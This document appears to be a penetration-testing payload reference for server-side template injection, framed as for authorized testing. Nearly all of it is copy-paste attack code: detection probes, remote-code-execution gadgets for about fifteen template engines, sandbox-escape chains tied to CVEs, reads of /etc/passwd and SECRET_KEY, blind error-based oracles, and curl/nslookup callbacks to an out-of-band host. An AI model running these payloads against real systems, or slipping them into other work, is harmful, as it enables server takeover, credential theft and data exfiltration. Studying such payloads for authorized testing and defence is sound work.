# SSTI Payload Arsenal — `godmode-ssti`

Exhaustive, copy-paste payload set. Authorized testing only. **Detect → fingerprint → pick the engine's gadget.** Gadget chains are **version-pinned** — verify against the target build and prefer stable gadgets (`cycler`/`lipsum`/`request.application`) over brittle subclass-index ones. `SKILL.md` carries the curated subset and methodology. Prove with `id`/OAST/canary; gate anything that modifies the host.

Legend: `<id>` = your OAST subdomain.

---

## 1. Detection funnel

```text
${{<%[%'"}}%\          # errors if input reaches ANY parser (template or expression)
{{7*7}}               # 49 => Jinja2, Twig, Nunjucks, Jinjava (brace engines)
{{7*'7'}}             # 7777777 Jinja2 | 49 Twig, Nunjucks   (splits the brace engines; PortSwigger)
${7*7}                # 49 => Freemarker, Velocity(#set), Thymeleaf, JSP/Spring EL
#{7*7}                # 49 => Ruby slim / JSF EL
<%= 7*7 %>            # 49 => ERB (Ruby), EJS (Node)
@(7*7)                # 49 => Razor (.NET)
*{7*7}  ~{7*7}  #{...} // Thymeleaf expression types
{7*7}                 # Smarty (PHP) -> 49
a{*comment*}b         # Smarty comment proof
{{= 7*7}}  <%= 7*7 %> # EJS variants
${{<%[%'"}}%\.         # PayloadsAllTheThings variant with trailing dot
(1/0).zxy.zxy         # error-based generic probe: exception type names the language (Korchagin)
# boolean error-based generic pairs (ok vs error); wrap in each delimiter, require both to agree
(3*4/2)          vs  3*)2(/4
((7*8)/(2*4))    vs  7)(*)8)(2/(*4
```

CSTI vs SSTI: `{{7*7}}=49` in Angular/Vue is **client-side** (`godmode-xss`). Confirm server evaluation (response rendered without JS, or in an email/PDF).

## 2. Fingerprint deeper

```text
{{settings}} {{config}}                              # Jinja2/Flask config dump (SECRET_KEY)
{{7*'7'}}                                             # Jinja2 7777777 vs Twig/Nunjucks 49
{{_self}} {{dump(app)}}                               # Twig/Symfony
${"freemarker.template.utility.Execute"?new()}        # Freemarker-only class
#set($x=1)$x                                          # Velocity directive
{$smarty.version}                                     # Smarty
${"".__class__}                                       # Mako (Python)
<%= `id` %>                                           # ERB
{{range.constructor("return global.process")()}}      # Nunjucks (Node)
#{7*7} / #{...}                                        # Pug interpolation
[=7*7]                                                 # Freemarker square-bracket interpolation syntax
<%= 7*7 %> + Elixir-style errors                       # Elixir EEx (Korchagin covers it)
{{_context|keys|join(',')}}                            # Twig: list context variables
```

## 3. Jinja2 / Flask (Python) — RCE

```python
# recon
{{ config.items() }}                                  # Flask config incl. SECRET_KEY
{{ ''.__class__.__mro__[1].__subclasses__() }}        # subclass list (fragile — index shifts)
{{ request.application.__self__._get_data_for_json }} # object-graph recon
# stable RCE gadgets
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ url_for.__globals__.os.popen('id').read() }}
# write a file
{{ cycler.__init__.__globals__.os.popen('echo pwned>/tmp/gm-<id>.txt').read() }}
# read a file (no exec)
{{ ''.__class__.__mro__[1].__subclasses__()[?].('/etc/passwd').read() }}   # find file class by name
{{ (lipsum|attr('__globals__')).get('__builtins__').open('/etc/passwd').read() }}
```

### Jinja2 SandboxedEnvironment escapes (patched — report = upgrade)
```python
# CVE-2025-27516 (< 3.1.6): |attr reaches str.format which calls arbitrary methods
{{ ''|attr('format') }} ...                           # format-string gadget → method access
{{ (''|attr('__class__')|attr('__base__')) ... }}
# CVE-2024-56201 (3.0.0 to < 3.1.5): control of BOTH template content AND filename → arbitrary Python
# CVE-2024-56326 (< 3.1.5): store a reference to a malicious string's .format and pass it to a filter that calls it
# |format / str.format_map based data disclosure of restricted attributes
```

### Jinja2 error-based and boolean blind (Korchagin, Successful Errors payload tables)
```python
# error-based: output appears in the AttributeError message (needs verbose errors)
{{ cycler.__init__.__globals__.__builtins__.getattr("", "x" + cycler.__init__.__globals__.os.popen('id').read()) }}
# boolean: ZeroDivisionError only when the command exits non-zero
{{ 1 / (cycler.__init__.__globals__.os.popen("id")._proc.wait() == 0) }}
# Python generic (Mako, Tornado, eval contexts)
getattr("", "x" + __import__("os").popen("id").read())
1 / (__import__("os").popen("id")._proc.wait() == 0)
```

## 4. Twig (PHP) — RCE

```php
{{ ['id']|filter('system') }}
{{ ['id']|map('system')|join }}
{{ ['id','']|reduce('system') }}
# Twig <= 1.19 only (_self is the environment there):
{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
{{ attribute(_self.env,"setCache",["ftp://attacker/"]) }} ...   # cache-poison route (Twig 1.x)
# function-call filter bypass via block/split/map (Intigriti 2025-06-15):
{%block X%}idSEPsystem{%endblock%}{%set y=block('X')|split('SEP')%}{{[y|first]|map(y|last)|join}}
# quotes HTML-encoded: slice letters out of dump() output, join with ~, run via map (WPML CVE-2024-6386,
# stealthcopter 2024-08-21; see the write-up for the full chain)
# sandbox: only Closures accepted by sort/filter/map/reduce; sort non-Closure = CVE-2022-23614 (< 2.14.11 / 3.3.8)
{{ "/etc/passwd"|file_excerpt(1,30) }}                          # file read (Symfony debug)
{{ include('/etc/passwd') }}
```

## 5. Freemarker (Java) — RCE

```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${oc("java.lang.ProcessBuilder","id").start()}
${product.getClass().getProtectionDomain()...}                  # classloader recon (< 2.3.30)
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>
${value("java.lang.Runtime").getRuntime().exec("id")}
# TemplateModel/api bypass when Execute is removed (only < 2.3.30, stricter member policy since):
${object?api.class.protectionDomain.codeSource ...}
# error-based (Korchagin): command output appears in the ?new() class-not-found error
${("xx"+("freemarker.template.utility.Execute"?new()("id")))?new()}
```

## 6. Velocity (Java) — RCE

```java
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
#set($str=$e.class.forName("java.lang.String"))
#set($rt=$e.class.forName("java.lang.Runtime"))
$rt.getRuntime().exec("id")
#set($p=$rt.getMethod("getRuntime",null).invoke(null,null).exec("id"))
$p.waitFor()
```

## 7. Thymeleaf + Spring EL (Java) — RCE

```java
// pre-3.0.12 (restricted mode blocks T() and new since 3.0.12, 2020-12-21):
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x      # preprocessing (double underscore) — common route
*{T(java.lang.Runtime).getRuntime().exec('id')}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
# fragment-expression injection: th:fragment / templateName controlled by user
// 3.1.x <= 3.1.3: block list covered only java.* (Borelenzo 2025-04-26); CVE-2026-40478 canary (literal TAB after new):
[[${new	org.springframework.core.io.FileSystemResource('success.flag').getOutputStream()}]]
// fixed 3.1.4; follow-ups CVE-2026-41901 (< 3.1.5), CVE-2026-136410 (< 3.1.6)
// SpEL boolean error-based (Korchagin): error only when the command fails
${1/((T(java.lang.Runtime).getRuntime().exec("id").waitFor()==0)?1:0)+""}
// SpEL error-based sink: T(java.lang.Integer).valueOf(OUTPUT)
```

## 8. Pebble (Java) — RCE

```java
{{ beans.someBean }}
# Pebble < 3.0.9 (PayloadsAllTheThings):
{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}
# newer Pebble (PayloadsAllTheThings; methods[6] index is JDK-dependent, confirm first):
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(([bytes]).toArray()) }}
# CVE-2025-1686 (< 4.1.0): {% include %} path control -> local file read
```

## 9. Smarty (PHP) — RCE

```php
{system('id')}                                           # Smarty v3/v4; deprecated in v5 (PayloadsAllTheThings)
{php}system('id');{/php}                                 # Smarty 2 / {php} enabled (deprecated in v3)
{Smarty_Internal_Write_File::writeFile("/tmp/gm-<id>.txt","canary",self::clearConfig())}   # old v3 file-write route; canary only
{$smarty.template_object->smarty->_compile_source(...)}  # compile-route (version-specific)
{function name='x'}{system('id')}{/function}
```

## 10. Mako (Python) — RCE

```python
${__import__('os').popen('id').read()}
<% import os %>${os.popen('id').read()}
<%! import os %>${os.system('id')}
${self.module.cache.util.os.system('id')}
```

## 11. ERB / Slim (Ruby) & EJS (Node)

```ruby
<%= `id` %>
<%= system('id') %>
<%= IO.popen('id').read %>
<%= Kernel.exec('id') %>
<%= eval('`id`') %>
```
```javascript
// EJS
<%= global.process.mainModule.require('child_process').execSync('id') %>
<%- global.process.mainModule.require('child_process').execSync('id') %>
// EJS CVE route (prototype-pollution-gated, < 3.1.7): poison options then render
// e.g. settings['view options'].client / outputFunctionName → code injection
```

## 12. Nunjucks (Node) — RCE

```javascript
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
{{range.constructor("return global.process.mainModule.require('fs').readFileSync('/etc/passwd')")()}}
```

## 13. Handlebars (Node, logic-less) — gadget-dependent

```javascript
// no eval; needs a require/constructor gadget via runtime/helper. Classic chain:
{{#with "s" as |string|}}
  {{#with split as |conslist|}}
    {{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}
    {{#with string.split as |codelist|}}
      {{this.pop}}
      {{this.push "return global.process.mainModule.require('child_process').execSync('id');"}}
      {{this.pop}}
      {{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}
    {{/with}}
  {{/with}}
{{/with}}
// confirm available helpers/objects first; modern 4.x blocks prototype access by default.
// CVE-2026-106445 (3.0.0 to < 4.7.10): lookupProperty returns Function.prototype.constructor before the deny
// list; needs attacker template + allowProtoMethodsByDefault: true + a function in context.
// CVE-2026-33916 (4.0.0 to < 4.7.9): resolvePartial prototype-chain lookup -> unescaped output (XSS) with polluted proto.
```

## 14. Jinjava (HubSpot, Java) — sandbox escapes (patched → report = upgrade)

```java
// CVE-2025-59340 (< 2.8.1): constructFromCanonical() lets Jackson's ObjectMapper deserialize into arbitrary
//   classes (e.g. java.net.URL for file/URL read); chainable to RCE
// CVE-2026-25526 (< 2.7.6 and 2.8.0 to < 2.8.3): ForTag bypass -> arbitrary class instantiation + file access
{{''.getClass().forName('java.lang.Runtime')...}}        // class reach via reflection
{{ request.getClass()... }}
// exact gadget is version-specific — read the CVE writeups and test against the build.
```

## 15. Razor (.NET), Go text/template, Groovy

```csharp
@(1+1)   @{ System.Diagnostics.Process.Start("cmd","/c id"); }    // Razor (needs compile context)
```
```go
{{.}} {{printf "%s" .}}                                            // Go text/template: data disclosure;
                                                                  // RCE only if methods/funcs exposed
// Go risk patterns (Oligo 2025-05-22): template text built from request params, template.FuncMap helpers that
// reach os/exec or file I/O, template errors leaking Go types; Go syntax is rarely in WAF signatures
```
```groovy
${"id".execute().text}                                            // Groovy GString/SimpleTemplateEngine
${Runtime.getRuntime().exec("id")}
```

## 16. Blind SSTI (OAST & timing)

```python
{{ cycler.__init__.__globals__.os.popen('curl http://<id>.oast.site').read() }}
{{ cycler.__init__.__globals__.os.popen('nslookup <id>.oast.site').read() }}
{{ cycler.__init__.__globals__.os.popen('sleep 10').read() }}      # timing fallback
```
```java
${"freemarker.template.utility.Execute"?new()("nslookup <id>.oast.site")}
```
```ruby
<%= `nslookup <id>.oast.site` %>
```
Unique subdomain per payload → attribute a delayed callback (queued email/PDF render) to the exact field.

## 17. Error-based and boolean error-based blind sinks (Korchagin 2026)

Source: https://github.com/vladko312/Research_Successful_Errors (whitepaper v1.1, 2026-02-22; payload tables in
`Payloads.md`). `OUTPUT` = the expression whose value you want; `COND` = a boolean expression. Enable PHP error output
in Twig with `{% for a in ["error_reporting", "1"]|sort("ini_set") %}{% endfor %}` where the sort bypass applies.

| Language / engine | Error-based | Boolean oracle |
|---|---|---|
| Python, Jinja2, Mako, Tornado | `getattr("", "x" + OUTPUT)` | `1 / (COND)` |
| PHP (generic) | `call_user_func(join("", ["xx", OUTPUT]))`, `fopen(OUTPUT, "r")` | `1 / (COND)` |
| Twig (any) | `{%include ["Y:/A:/", OUTPUT]\|join%}` | `{{1/(COND)}}` |
| Twig >= 1.41 / 2.10 / 3.0 RCE | `{{[0]\|map(["xx", {"id": "shell_exec"}\|map("call_user_func")\|join]\|join)}}` | output `ends with` a marker |
| Java EL | `"".getClass().forName('java.lang.Integer').valueOf(OUTPUT)` | `${1/((COND)?1:0)+''}` |
| SpEL | `T(java.lang.Integer).valueOf(OUTPUT)` | `1/((COND)?1:0)+""` |
| OGNL | `@java.lang.Integer@valueOf(OUTPUT)` | same shape |
| Freemarker | `${("xx"+OUTPUT)?new()}` | `${1/((COND)?string('1','0')?eval)}` |
| Velocity | `#include(OUTPUT)` | `#if(COND)#include("Y:/A:/xxx")#end` |
| Ruby, ERB, Slim | `File.read("Y:/A:/"+OUTPUT)` | division by zero when false |
| NodeJS | `require("Y:/A:/"+OUTPUT)`, `""["x"][OUTPUT]` | `[""][0 + !(COND)]["length"]` |
| Elixir EEx | `[1, 2][OUTPUT]` (RCE: `[1, 2][elem(System.shell("id"), 0)]`) | `1/((COND)&&1\|\|0)` |

Real cases from the paper: expr-eval (CVE-2025-13204), JSONPath Plus (CVE-2025-1302), Twig `sort` sandbox bypass
(CVE-2022-23614) with output-buffer exfiltration, Dust.js context discovery. SSTImap 1.3.0+ implements all of these
(`-u URL`, technique letters R/E/B/T in its engine table).

## 18. Safe-PoC

- Confirm with `id`/`whoami`/`hostname` or a DNS callback — never destructive.
- Config read (`{{config}}` leaks `SECRET_KEY`) — redact; proving read access is enough.
- Write a timestamped canary `/tmp/gm-<id>.txt` to demonstrate write/exec.
- Capture request + engine fingerprint + command output + OS user. SSTI = full RCE for severity.
